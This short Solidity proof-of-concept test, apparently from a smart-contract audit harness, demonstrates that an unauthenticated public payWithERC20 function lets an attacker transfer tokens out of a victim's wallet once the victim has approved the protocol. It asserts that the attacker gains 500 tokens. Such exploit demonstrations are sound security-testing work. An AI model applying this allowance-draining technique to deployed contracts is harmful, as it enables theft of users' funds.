// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_277_L12_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);

        _victim(victim);
        _attacker(attacker);
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Normal setup: victim holds tokens and approves the protocol so it can charge fees.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker abuses the unauthenticated public payWithERC20 to pull victim's tokens.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 500e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker) - attackerBefore, 500e18, "attacker did not gain");
        assertEq(victimBefore - mockToken.balanceOf(victim), 500e18, "victim did not lose");
    }
}
